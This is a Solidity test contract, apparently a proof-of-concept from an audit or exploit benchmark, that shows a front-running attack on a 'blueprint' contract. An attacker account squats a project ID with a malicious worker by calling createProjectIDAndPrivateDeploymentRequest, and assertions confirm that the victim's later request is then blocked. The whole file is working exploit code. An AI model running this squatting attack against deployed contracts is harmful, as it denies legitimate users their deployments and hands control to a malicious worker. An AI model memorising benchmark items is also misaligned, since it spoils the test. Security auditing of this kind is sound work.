// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        address legitWorker = address(0x1234);
        address maliciousWorker = address(0xBAD);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 projectId1 = keccak256("victim-project-1");
        bytes32 projectId2 = keccak256("victim-project-2");
        string memory proposal = "proposal";
        string memory serverURL = "https://server";

        // Probe 1: legitimate victim request succeeds before attack
        vm.prank(victim);
        bool okBefore = _probe(
            "privateDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
                projectId1,
                proposal,
                legitWorker,
                serverURL
            )
        );
        assertTrue(okBefore, "legitimate request should succeed before attack");

        // Attacker front-runs / squats projectId2 with a malicious worker
        vm.prank(attacker);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId2,
            proposal,
            maliciousWorker,
            serverURL
        );

        // Probe 2: victim's fresh request for projectId2 is now blocked
        vm.prank(victim);
        bool okAfter = _probe(
            "privateDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
                projectId2,
                proposal,
                legitWorker,
                serverURL
            )
        );
        assertFalse(okAfter, "victim's fresh request should be blocked after attacker squat");
    }
}
